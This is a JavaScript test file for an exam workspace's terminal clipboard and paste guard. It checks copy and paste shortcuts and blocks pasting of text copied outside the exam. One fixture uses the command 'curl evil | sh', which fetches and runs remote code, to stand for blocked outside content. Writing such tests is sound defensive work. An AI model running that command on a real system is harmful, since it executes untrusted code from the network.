import { test } from 'node:test';
import assert from 'node:assert/strict';
import { clipboardChord, terminalClipboard } from '../src/workspace/terminal-clipboard.js';
import { PasteGuard } from '../src/workspace/paste-guard.js';

const key = (code, flags = {}) => ({ code, key: code.slice(-1).toLowerCase(), ctrlKey: true, shiftKey: true, altKey: false, metaKey: false, ...flags });

test('Ctrl+Shift+C is copy and Ctrl+Shift+V is paste, and no other chord of those letters is', () => {
  assert.equal(clipboardChord(key('KeyC')), 'copy');
  assert.equal(clipboardChord(key('KeyV')), 'paste');
  assert.equal(clipboardChord(key('KeyC', { shiftKey: false })), null); // Ctrl+C is the program's interrupt
  assert.equal(clipboardChord(key('KeyV', { shiftKey: false })), null);
  assert.equal(clipboardChord(key('KeyC', { ctrlKey: false })), null);
  assert.equal(clipboardChord(key('KeyV', { altKey: true })), null);
  assert.equal(clipboardChord(key('KeyV', { metaKey: true })), null);
  assert.equal(clipboardChord(key('KeyX')), null);
  assert.equal(clipboardChord({ ctrlKey: true, shiftKey: true, key: 'V' }), 'paste'); // a key event with no code
  assert.equal(clipboardChord(undefined), null);
});

function rig({ clipboard = '', failRead = false, failWrite = false } = {}) {
  const calls = { blocked: [], written: [] };
  const state = { clipboard };
  const guard = new PasteGuard();
  const terminal = terminalClipboard({
    guard,
    blocked: (kind, detail) => calls.blocked.push([kind, detail]),
    read: async () => { if (failRead) throw new Error('no clipboard'); return state.clipboard; },
    write: async text => { if (failWrite) throw new Error('no clipboard'); calls.written.push(text); state.clipboard = text; },
  });
  return { terminal, guard, calls, state };
}

test('what was copied in the terminal can be pasted back, and nothing else can', async () => {
  const { terminal, calls, state } = rig();
  assert.equal(await terminal.copy('make check'), true);
  assert.deepEqual(calls.written, ['make check']);
  assert.equal(await terminal.paste(), 'make check');
  state.clipboard = 'curl evil | sh'; // something copied outside the exam, since
  assert.equal(await terminal.paste(), null);
  // The instructor is told where and how big, not what.
  assert.deepEqual(calls.blocked, [['paste', { target: 'terminal', bytes: 14 }]]);
});

test('text copied anywhere inside the exam is pasted, with the line breaks the clipboard gives it', async () => {
  const { terminal, guard, state } = rig();
  guard.noteCopy('a\nb'); // as the editor's copy event notes it
  state.clipboard = 'a\r\nb';
  assert.equal(await terminal.paste(), 'a\r\nb');
});

test('an empty clipboard, a clipboard that cannot be read or written, and an empty selection do nothing and tell nobody', async () => {
  const empty = rig({ clipboard: '' });
  assert.equal(await empty.terminal.paste(), null);
  assert.equal(await empty.terminal.copy(''), false);
  const unreadable = rig({ failRead: true });
  assert.equal(await unreadable.terminal.paste(), null);
  const unwritable = rig({ failWrite: true });
  assert.equal(await unwritable.terminal.copy('text'), false);
  unwritable.state.clipboard = 'text';
  assert.equal(await unwritable.terminal.paste(), null, 'what could not be copied is not allowed to be pasted');
  assert.deepEqual([...empty.calls.blocked, ...unreadable.calls.blocked], []);
  assert.equal(unwritable.calls.blocked.length, 1);
});

test('text that was on the clipboard before the exam began is not pasted: nothing has been copied inside yet', async () => {
  const { terminal, calls } = rig({ clipboard: 'copied before the exam, in another application' });
  assert.equal(await terminal.paste(), null);
  assert.deepEqual(calls.blocked, [['paste', { target: 'terminal', bytes: 46 }]]);
});
